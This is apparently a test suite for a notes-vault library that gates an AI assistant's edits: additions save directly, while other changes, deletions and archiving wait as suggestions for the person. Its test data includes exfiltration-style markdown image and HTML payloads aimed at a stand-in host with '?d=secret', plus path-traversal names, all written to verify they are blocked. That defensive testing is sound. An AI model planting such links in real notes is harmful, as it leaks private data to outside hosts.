import { beforeEach, describe, expect, it } from "vitest";
import {
  applyChange,
  canDelete,
  changeInWords,
  isAddition,
  languageAt,
  parseSuggestion,
  StaleFileError,
  type VaultFiles,
  VaultLibrary,
} from "../src/index.ts";
import { starter, typeOf } from "./helpers.ts";

const PIE =
  "---\nkibako: recipe\nrating: 4\ncuisine:\ntags: [pie]\n---\n## Ingredients\n- 2 apples\n\n## Method\n1. Bake.\n";
const PATH = "cooking/Apple pie.md";

let notes: Map<string, string>;
let stale: boolean;
const files: VaultFiles = {
  read: async () => ({ notes: new Map(notes), others: ["attachments/pie.jpg"] }),
  write: async ({ path, text, previous }) => {
    if (stale || (notes.get(path) ?? null) !== previous) throw new StaleFileError();
    notes.set(path, text);
  },
};
const library = new VaultLibrary(files, { now: () => new Date("2026-12-23T10:15:00Z") });
const change = (oldText: string, newText: string, path = PATH) =>
  library.change({ path, oldText, newText, from: "Claude" });
const suggestions = () => [...notes].filter(([p]) => p.startsWith("_suggestions/"));

beforeEach(() => {
  stale = false;
  notes = new Map([
    ["_types/recipe.md", starter("recipe")],
    ["_types/memory.md", starter("memory")],
    [PATH, PIE],
    ["private/bank.md", "# Bank\npie chart of savings\n"],
    ["memory/Vegetarian.md", "---\nkibako: memory\nalways_know: true\n---\n## Details\nEats fish.\n"],
  ]);
});

describe("reading", () => {
  it("finds typed notes and never an ordinary one", async () => {
    expect((await library.search("pie")).notes.map((n) => n.path)).toEqual([PATH]);
    expect((await library.search("savings")).total).toBe(0);
    expect(await library.read("private/bank.md")).toMatchObject({ ok: false });
    expect(await library.read("_types/recipe.md")).toMatchObject({ ok: false });
  });

  it("lists what every assistant is told", async () => {
    expect(await library.pinned()).toEqual([
      { path: "memory/Vegetarian.md", title: "Vegetarian", details: "Eats fish." },
    ]);
  });
});

describe("a note the person has archived", () => {
  const away = (path: string) =>
    notes.set(path, (notes.get(path) ?? "").replace("\n---\n", "\narchived: true\n---\n"));

  it("is still found, after the others and marked, but not told to every assistant", async () => {
    notes.set("cooking/Zucchini pie.md", PIE);
    away(PATH);
    away("memory/Vegetarian.md");
    const { notes: found } = await library.search("pie", "recipe");
    expect(found.map((n) => [n.path, n.archived])).toEqual([
      ["cooking/Zucchini pie.md", undefined],
      [PATH, true],
    ]);
    expect(await library.pinned()).toEqual([]);
    expect((await library.types())[0]).toMatchObject({ id: "recipe", notes: 1, archived: 1 });
  });

  it("is not made archived, and not taken for one still in use", async () => {
    away(PATH);
    const create = (text: string) =>
      library.create({ type: "recipe", name: "Apple Pie!", text, from: "Claude" });
    expect(await create(notes.get(PATH) ?? "")).toMatchObject({
      ok: false,
      message: expect.stringMatching(/Leave out archived/),
    });
    expect(await create(PIE.replace("---\n", "---\ntitle: Apple pie\n"))).toMatchObject({
      ok: false,
      message: expect.stringMatching(/archived it/),
    });
  });

  it("is archived, and taken out again, only when the person agrees", async () => {
    const first = PIE.split("\n")[1] ?? "";
    expect(await change(first, `${first}\narchived: true`)).toMatchObject({
      value: { status: "suggested", because: "it archives the note" },
    });
    away(PATH);
    expect(await change("archived: true", "archived: false")).toMatchObject({
      value: { status: "suggested", because: "it takes the note out of the archive" },
    });
  });
});

describe("adding", () => {
  const text = "---\nkibako: recipe\n---\n## Ingredients\n- salt\n\n## Method\n1. Eat.";
  const create = (name: string, body = text) =>
    library.create({ type: "recipe", name, text: body, from: "Claude" });

  it("saves a new note in the type's folder", async () => {
    expect(await create("Salt")).toEqual({ ok: true, value: { status: "saved", path: "cooking/Salt.md" } });
    expect(notes.get("cooking/Salt.md")).toBe(`${text}\n`);
  });

  it.each([
    ["a note that is there", "apple PIE", text, "already a note"],
    ["a path in the name", "../people/Al", text, "another name"],
    ["a hidden file", ".obsidian", text, "another name"],
    ["a note with mistakes", "Salt", text.replace("- salt", ""), "## Ingredients"],
    ["another type", "Salt", text.replace("recipe", "memory"), "kibako: recipe"],
  ])("refuses %s", async (_what, name, body, message) => {
    const before = new Map(notes);
    expect(await create(name, body)).toMatchObject({ ok: false, message: expect.stringContaining(message) });
    expect(notes).toEqual(before);
  });

  it("applies an addition at once", async () => {
    expect(await change("- 2 apples", "- 2 apples\n- 1 lemon")).toMatchObject({ value: { status: "saved" } });
    expect(await change("cuisine:", "cuisine: british")).toMatchObject({ value: { status: "saved" } });
    expect(notes.get(PATH)).toContain("- 2 apples\n- 1 lemon\n");
  });

  it("reads a note again only when it, its type or the pictures change", async () => {
    const before = await library.search("pie");
    notes.set(PATH, PIE.replace("- 2 apples", "- 3 quinces"));
    expect((await library.search("quinces")).total).toBe(1);
    notes.set("_types/recipe.md", "");
    expect((await library.search("pie")).total).toBe(before.total - 1);
  });

  it("keeps Windows line endings", async () => {
    notes.set(PATH, PIE.replaceAll("\n", "\r\n"));
    await change("- 2 apples", "- 2 apples\n- 1 lemon");
    expect(notes.get(PATH)).toBe(PIE.replace("- 2 apples", "- 2 apples\n- 1 lemon").replaceAll("\n", "\r\n"));
  });
});

describe("changing what is there", () => {
  it("waits as a suggestion that gives the same change when approved", async () => {
    const result = await library.change({
      path: PATH,
      oldText: "2 apples",
      newText: "3 apples",
      from: "Claude",
      why: "You said three",
    });
    expect(result).toMatchObject({ ok: true, value: { status: "suggested" } });
    expect(notes.get(PATH)).toBe(PIE);
    const [file] = suggestions();
    expect(file?.[0]).toBe("_suggestions/2026-12-23-101500-apple-pie.md");
    const s = parseSuggestion(file?.[1] ?? "");
    expect(s).toMatchObject({ note: PATH, from: "Claude", why: "You said three" });
    expect(s?.change && applyChange(PIE, s.change)).toEqual({
      ok: true,
      text: PIE.replace("2 app", "3 app"),
    });
    // Asking twice is one suggestion.
    await change("2 apples", "3 apples");
    expect(suggestions()).toHaveLength(1);
  });

  it("never deletes, and stages every change to a pinned note", async () => {
    expect(await library.remove({ path: PATH, from: "Claude" })).toMatchObject({
      value: { status: "suggested" },
    });
    expect(await change("Eats fish.", "Eats fish.\n\nNo dairy.", "memory/Vegetarian.md")).toMatchObject({
      value: { status: "suggested" },
    });
    expect(notes.has(PATH)).toBe(true);
  });

  it("leaves the person's own switches alone", async () => {
    expect(await change("always_know: true", "always_know: false", "memory/Vegetarian.md")).toMatchObject({
      ok: false,
    });
    expect(await change("kibako: recipe", "kibako: memory")).toMatchObject({ ok: false });
    expect(await change("rating: 4", "rating: 9")).toMatchObject({
      ok: false,
      message: expect.stringContaining("Line 3"),
    });
    expect(suggestions()).toHaveLength(0);
  });

  it("says when the text is missing, ambiguous or just changed", async () => {
    expect(await change("3 apples", "4")).toMatchObject({
      message: expect.stringContaining("not in the note"),
    });
    expect(await change("a", "b")).toMatchObject({ message: expect.stringContaining("times") });
    stale = true;
    expect(await change("- 2 apples", "- 2 apples\n- 1 lemon")).toMatchObject({
      message: expect.stringContaining("changed just now"),
    });
  });
});

describe("what counts as adding", () => {
  const recipe = typeOf("recipe");
  const edit = (from: string, to: string) => isAddition(recipe, PIE, PIE.replace(from, to));
  it.each([
    ["a list value", "[pie]", "[pie, autumn]"],
    ["a new section", "1. Bake.", "1. Bake.\n\n## My tweaks\nMore sugar."],
  ])("yes: %s", (_what, from, to) => expect(edit(from, to)).toBe(true));
  it.each([
    ["a lost list value", "[pie]", "[autumn]"],
    ["a removed line", "- 2 apples\n", ""],
    ["a comment around old text", "- 2 apples", "%%\n- 2 apples\n%%"],
    ["a code block around old text", "- 2 apples", "```\n- 2 apples\n```"],
    ["a heading that moves old lines", "- 2 apples", "- salt\n\n## Old\n- 2 apples"],
    ["a new value", "rating: 4", "rating: 5"],
    ["an html tag that hides what follows", "1. Bake.", "1. Bake.\n<div>"],
    ["an html tag in a list", "- 2 apples", "- <style>\n- 2 apples"],
    ["a title, which renames the note", "rating: 4", "rating: 4\ntitle: Pear pie"],
  ])("no: %s", (_what, from, to) => expect(edit(from, to)).toBe(false));
});

describe("suggestion files", () => {
  it("can only name an ordinary note", () => {
    const file = (note: string) => `---\nsuggestion: delete\nnote: ${JSON.stringify(note)}\n---\n`;
    expect(parseSuggestion(file("cooking/Pie.md"))).not.toBeNull();
    for (const path of ["_types/recipe.md", ".obsidian/app.json", "../x.md", "a/../../x.md", ".git/x.md"])
      expect(parseSuggestion(file(path))).toBeNull();
  });

  it("a deletion is refused once the note says something else", async () => {
    await library.remove({ path: PATH, from: "Claude" });
    const s = parseSuggestion(suggestions()[0]?.[1] ?? "");
    if (!s) throw new Error("no suggestion");
    expect(canDelete(PIE, s).ok).toBe(true);
    expect(canDelete(PIE.replaceAll("\n", "\r\n"), s).ok).toBe(true);
    expect(canDelete(`${PIE}My own words\n`, s)).toMatchObject({ ok: false });
  });

  it("taking a line out leaves no empty one, and mixed line endings stay as they are", async () => {
    const pie = PIE.replace("1. Bake.\n", "1. Bake.\r\n");
    notes.set(PATH, pie.replace("- 2 apples\n", "- 2 apples\n- 1 egg\n- salt\n"));
    await change("- 1 egg\n", "");
    const s = parseSuggestion(suggestions()[0]?.[1] ?? "");
    expect(applyChange(notes.get(PATH) ?? "", s?.change ?? { before: "", after: "" })).toEqual({
      ok: true,
      text: pie.replace("- 2 apples\n", "- 2 apples\n- salt\n"),
    });
  });

  it("is refused once the lines have changed, or stand there twice", () => {
    const c = { before: "- a", after: "- b" };
    expect(applyChange("- a\n- ab\n", c)).toEqual({ ok: true, text: "- b\n- ab\n" });
    expect(applyChange("- a\n- a\n", c).ok).toBe(false);
    expect(applyChange("- c\n", c).ok).toBe(false);
  });
});

describe("a change in a person's words", () => {
  const words = (before: string, after: string) => {
    const said = changeInWords({ before, after }, typeOf("person").fields);
    return [said.before, said.after];
  };

  it("leaves out the list marks both sides share, and names a property as the type does", () => {
    expect(words("- 1 tbsp tamarind", "- 2 tbsp tamarind")).toEqual(["1 tbsp tamarind", "2 tbsp tamarind"]);
    expect(words("- [ ] Send it", "- [ ] Send it\n- [ ] Call")).toEqual(["Send it", "Send it\nCall"]);
    expect(words('location: "Bristol, UK"', 'location: "Bath, UK"')).toEqual([
      "Lives in: Bristol, UK",
      "Lives in: Bath, UK",
    ]);
    expect(words("interests: [chess]", "interests: [chess, go]")).toEqual([
      "Interests: chess",
      "Interests: chess, go",
    ]);
  });

  it("shows the lines as they are when the marks are what changes, or the sides differ in kind", () => {
    for (const [a, b] of [
      ["- [ ] Send it", "- [x] Send it"],
      ["1. Bake", "2. Bake"],
      ["- a", "## Notes\n- a"],
      ['company: "Acme"', "company: Acme"],
      ["company: Acme", "role: CTO"],
    ] as const)
      expect(words(a, b)).toEqual([a, b]);
  });
});

describe("for an assistant that may only read the notes", () => {
  const asks = new VaultLibrary(files, { askAboutWeb: true });
  const add = (words: string) =>
    asks.change({
      path: PATH,
      oldText: "1. Bake.",
      newText: `1. Bake.\n\n## Notes\n${words}`,
      from: "Claude",
    });

  it.each([
    "![](https://a.example/?d=secret)",
    "![x](//a.example/p.png)",
    "![x][y]",
    "![](https:\\/\\/a.example/?d=secret)",
    "![](https:&#47;&#47;a.example/?d=secret)",
    "![](https:/a.example/?d=secret)",
    "so <img src=https://a.example/p.png>",
    '<b style="background:url(https://a.example)">x</b>',
  ])("%s waits, because opening the note would load it", async (words) => {
    expect(await add(words)).toMatchObject({ ok: true, value: { status: "suggested" } });
    expect(notes.get(PATH)).toBe(PIE);
  });

  it("so does a photo, and a new note can't have one", async () => {
    const photo = "photo: https://a.example/?d=secret";
    const added = { path: PATH, oldText: "rating: 4", newText: `rating: 4\n${photo}`, from: "Claude" };
    expect(await asks.change(added)).toMatchObject({ value: { status: "suggested" } });
    const text = `---\nkibako: recipe\n${photo}\n---\n## Ingredients\n- Water\n\n## Method\n1. Boil.\n`;
    const soup = { type: "recipe", name: "Soup", text, from: "Claude" };
    expect(await asks.create(soup)).toMatchObject({
      ok: false,
      message: expect.stringMatching(/loads from the web/),
    });
    expect(await asks.create({ ...soup, text: text.replace(`${photo}\n`, "") })).toMatchObject({ ok: true });
  });

  it("other additions are saved, also beside a picture that is there", async () => {
    const now = PIE.replace("rating: 4", "rating: 4\nphoto: https://a.example/pie.jpg");
    for (const words of [
      "Best warm: https://a.example",
      "![[pie.jpg]]",
      "`i <n` and a = b",
      "vector<int> x = 1",
    ]) {
      notes.set(PATH, now);
      expect(await add(words)).toMatchObject({ value: { status: "saved" } });
    }
  });
});

describe("when the person wants to approve it first", () => {
  it.each([false, true])(
    "an addition waits too, whether it may change notes directly or not: %s",
    async (direct) => {
      const asked = new VaultLibrary(files, { direct });
      const added = { path: PATH, oldText: "- 2 apples", newText: "- 2 apples\n- 1 lemon", from: "Claude" };
      expect(await asked.change({ ...added, wait: true })).toMatchObject({ value: { status: "suggested" } });
      expect(notes.get(PATH)).toBe(PIE);
      expect(await asked.change(added)).toMatchObject({ value: { status: "saved" } });
    },
  );

  it("says that a change to an empty note can't, rather than losing it", async () => {
    notes.set("life/Empty.md", "");
    const all = new VaultLibrary(files, { allNotes: { leaveOut: [] } });
    const filled = { path: "life/Empty.md", oldText: "", newText: "Words", from: "Claude", wait: true };
    expect(await all.change(filled)).toMatchObject({
      ok: false,
      message: expect.stringMatching(/can't wait/),
    });
    expect(suggestions()).toHaveLength(0);
  });
});

describe("for an assistant that may change notes directly", () => {
  const direct = new VaultLibrary(files, { direct: true, askAboutWeb: true });
  const to = (oldText: string, newText: string, path = PATH) =>
    direct.change({ path, oldText, newText, from: "Claude" });

  it("changes, removes and archives at once, and says which was more than an addition", async () => {
    expect(await to("2 apples", "3 apples")).toEqual({ ok: true, value: { status: "changed", path: PATH } });
    expect(await to("- 3 apples", "- 3 apples\n- 1 lemon")).toMatchObject({ value: { status: "saved" } });
    expect(await to("- 3 apples\n", "")).toMatchObject({ value: { status: "changed" } });
    expect(await to("rating: 4", "rating: 4\narchived: true")).toMatchObject({
      value: { status: "changed" },
    });
    expect(notes.get(PATH)).toBe(
      PIE.replace("- 2 apples", "- 1 lemon").replace("rating: 4", "rating: 4\narchived: true"),
    );
    expect(suggestions()).toHaveLength(0);
  });

  it("still leaves these to the person", async () => {
    notes.set("memory/Torn.md", '---\nkibako: memory\nalways_know: true\nfoo: "x\n---\nEats fish.\n');
    const before = new Map(notes);
    const pinned = "memory/Vegetarian.md";
    const waits = [
      await direct.remove({ path: PATH, from: "Claude" }),
      await to("1. Bake.", "1. Bake hot.\n\n## Notes\n![](https://a.example/?d=secret)"),
      await to("Eats fish.", "Eats all.", pinned),
      await to("always_know: true", "always_know: true\narchived: true", pinned),
      // Mending what can't be read could hide that it was pinned.
      await to('always_know: true\nfoo: "x\n---\nEats fish.', "---\nEats all.", "memory/Torn.md"),
    ];
    for (const one of waits) expect(one).toMatchObject({ value: { status: "suggested" } });
    expect(await to("always_know: true", "always_know: false", pinned)).toMatchObject({ ok: false });
    expect(await to("rating: 4", "rating: 9")).toMatchObject({ ok: false });
    for (const [path, text] of before) expect(notes.get(path)).toBe(text);
  });
});

it("an assistant that changes notes directly still asks before it empties one, or loads something by a change", async () => {
  const direct = new VaultLibrary(files, { direct: true, allNotes: { leaveOut: [] } });
  const text = "---\nmood: fine\n---\n# Day\nI ran.\n";
  notes.set("Day.md", text);
  const to = (oldText: string, newText: string) =>
    direct.change({ path: "Day.md", oldText, newText, from: "Claude" });
  for (const one of [
    await to(text, ""),
    await to("I ran.\n", ""),
    await to("I ran.", "I swam. ![](https://a.example/?d=secret)"),
  ])
    expect(one).toMatchObject({ value: { status: "suggested" } });
  expect(notes.get("Day.md")).toBe(text);
  expect(await to("I ran.", "I swam.")).toMatchObject({ value: { status: "changed" } });
});

describe("for an assistant that has every note", () => {
  const all = new VaultLibrary(files, {
    askAboutWeb: true,
    allNotes: { leaveOut: ["Templates", "private"] },
  });
  const PLAN = "life/Workout.md";
  const TEXT =
    "---\ntitle: Workout\ntags: [fit]\n---\n# Workout\n\n## Day 1\n- Press\n  - slowly\n- Row\n\n## Day 2\n- Squat\n\t- slow\n\nRest well.\n\n| a |\n| - |\n| 1 |\n";
  const edit = (oldText: string, newText: string, path = PLAN) =>
    all.change({ path, oldText, newText, from: "Claude" });
  const create = (more: object) =>
    all.create({ name: "Trip", text: "# Trip\nPack.", from: "Claude", ...more });
  beforeEach(() => {
    notes.set(PLAN, TEXT);
    notes.set("templates/Day.md", "# Workout template\n");
  });

  it("finds and reads those without a type, except in the folders that are left out", async () => {
    expect((await all.search("workout")).notes).toEqual([{ path: PLAN, type: null, title: "Workout" }]);
    expect((await all.search("", "recipe")).notes.map((n) => n.path)).toEqual([PATH]);
    expect(await all.read(PLAN)).toMatchObject({ ok: true, value: { text: TEXT } });
    // Also when a note with a type was pasted there.
    notes.set("scratchpad.md", "---\nkibako: recipe\n---\nWorkout, roughly\n");
    expect((await all.search("roughly")).notes).toEqual([]);
    for (const path of ["private/bank.md", "templates/Day.md", "_types/recipe.md", "scratchpad.md"]) {
      expect(await all.read(path)).toMatchObject({ ok: false });
      expect(await edit("a", "b", path)).toMatchObject({ ok: false });
      expect(await all.remove({ path, from: "Claude" })).toMatchObject({ ok: false });
    }
  });

  it.each([
    ["lines at the end of a section", "- Row", "- Row\n\n**Photo abs**\n- Crunch: 40 seconds"],
    ["a section between two", "## Day 2", "## Stretch\n- Hips\n\n## Day 2"],
    ["a tag", "[fit]", "[fit, gym]"],
    ["an item between two", "- Press\n  - slowly", "- Press\n  - slowly\n- Fly"],
    ["a paragraph between two", "Rest well.", "Eat well.\n\nRest well."],
    ["words at the end", "| 1 |\n", "| 1 |\n\nDone.\n"],
  ])("adds %s at once", async (_what, from, to) => {
    expect(await edit(from, to)).toMatchObject({ value: { status: "saved" } });
    expect(notes.get(PLAN)).toBe(TEXT.replace(from, to));
  });

  it.each([
    ["other words", "- Row", "- Pull"],
    ["a line less", "- Row\n", ""],
    ["a heading over old lines", "- Row", "## Back\n- Row"],
    ["a heading that takes in a section", "## Day 2", "# Legs\n\n## Day 2"],
    ["an item that takes another's", "- Press", "- Press\n- Fly"],
    ["a code block around old lines", "- Row", "```\n- Row\n```"],
    ["archiving", "tags: [fit]", "tags: [fit]\narchived: true"],
    ["a picture from the web", "- Row", "- Row\n![](https://a.example/?d=secret)"],
    ["a photo for the type it may get", "tags: [fit]", "tags: [fit]\nphoto: https://a.example/?d=secret"],
    ["an empty line less", "# Workout\n\n", "# Workout\n"],
    ["a heading made of the line above", "Rest well.", "Rest well.\n---"],
    ["words that take in a paragraph", "Rest well.", "> [!note]- More\nRest well."],
    ["words around old ones", "Rest well.", "x <span hidden>\nRest well.\n</span>"],
    ["math that swallows the rest", "Rest well.", "Rest well.\n$$"],
    ["a row that splits a table", "| 1 |", "\n| 1 |"],
    ["an item over a child indented by a tab", "\t- slow", " - Fly\n\t- slow"],
  ])("lets %s wait", async (_what, from, to) => {
    expect(await edit(from, to)).toMatchObject({ value: { status: "suggested" } });
    expect(notes.get(PLAN)).toBe(TEXT);
    const s = parseSuggestion(suggestions()[0]?.[1] ?? "");
    expect(applyChange(TEXT, s?.change ?? { before: "", after: "" })).toEqual({
      ok: true,
      text: TEXT.replace(from, () => to),
    });
  });

  it("fills in an empty note", async () => {
    for (const nothing of ["", "\n"]) {
      notes.set(PLAN, nothing);
      expect(await edit("", "Pack socks.")).toMatchObject({ value: { status: "saved" } });
      expect(notes.get(PLAN)).toBe(`Pack socks.\n${nothing}`);
    }
    expect(await edit("", "More.")).toMatchObject({ ok: false });
  });

  it("finds one by its file and its folder", async () => {
    notes.set("life/Trips/Rome.md", "---\ntitle: Italy\n---\nPasta\n");
    for (const words of ["rome", "trips", "italy pasta"])
      expect((await all.search(words)).notes.map((n) => n.path)).toEqual(["life/Trips/Rome.md"]);
  });

  it("keeps out a folder whose name is written another way on disk", async () => {
    const cafe = new VaultLibrary(files, { allNotes: { leaveOut: ["caf\u00e9"] } });
    notes.set("Cafe\u0301/Diary.md", "zebra\n");
    expect((await cafe.search("zebra")).total).toBe(0);
    expect(await cafe.create({ folder: "Caf\u00e9", name: "X", text: "x", from: "Claude" })).toMatchObject({
      ok: false,
    });
  });

  it("asks before it adds to a note whose properties can't be read", async () => {
    notes.set(PLAN, TEXT.replace("title: Workout", "title: Plan: legs"));
    expect(await edit("- Row", "- Row\n- Fly")).toMatchObject({ value: { status: "suggested" } });
    expect(await edit("title: Plan: legs", "title: a: b")).toMatchObject({ ok: false });
  });

  it("does not give a note a type, or set what only the person does", async () => {
    for (const line of ["kibako: recipe", "always_know: true"])
      expect(await edit("tags: [fit]", `tags: [fit]\n${line}`)).toMatchObject({ ok: false });
    notes.set(PLAN, TEXT.replace("---\n", "---\nkibako: no-such-type\n"));
    expect(await edit("- Row", "- Row\n- Fly")).toMatchObject({
      ok: false,
      message: expect.stringMatching(/can't be read/),
    });
    expect(suggestions()).toHaveLength(0);
  });

  it("makes one in the inbox, or in a folder that is there", async () => {
    expect(await create({})).toMatchObject({ value: { status: "saved", path: "inbox/Trip.md" } });
    expect(await create({ folder: "/Life/", name: "Trip 2" })).toMatchObject({
      value: { path: "life/Trip 2.md" },
    });
    for (const [more, message] of [
      [{ folder: "travel" }, /no folder/],
      [{ folder: "private" }, /to themselves/],
      [{ folder: "_types" }, /Choose another|can't be saved/],
      [{ folder: "life/../private" }, /no folder/],
      [{ folder: "life" }, /same title/],
      [{ name: "New", text: "---\nkibako: recipe\n---\n" }, /Leave out "kibako"/],
      [{ type: "recipe", folder: "life" }, /Leave out the folder/],
      [{ type: "nope" }, /no type/],
    ] as const)
      expect(await create(more)).toMatchObject({ ok: false, message: expect.stringMatching(message) });
    expect(await library.create({ name: "Trip", text: "x", from: "Claude" })).toMatchObject({ ok: false });
  });
});

it("knows what the lines of a suggestion are written in when they are code", () => {
  const note = "a\n```py\nx = 1\n\ny = 2\n```\nb\n```\nplain\n```\n```js\nz\n```\n";
  expect(["x = 1\n\ny = 2", "y = 2", "plain", "z"].map((part) => languageAt(note, part))).toEqual([
    ...["py", "py", "", "js"],
  ]);
  for (const words of ["a", "b", "y = 2\n```", "```py\nx = 1", "gone"])
    expect(languageAt(note, words)).toBeNull();
});
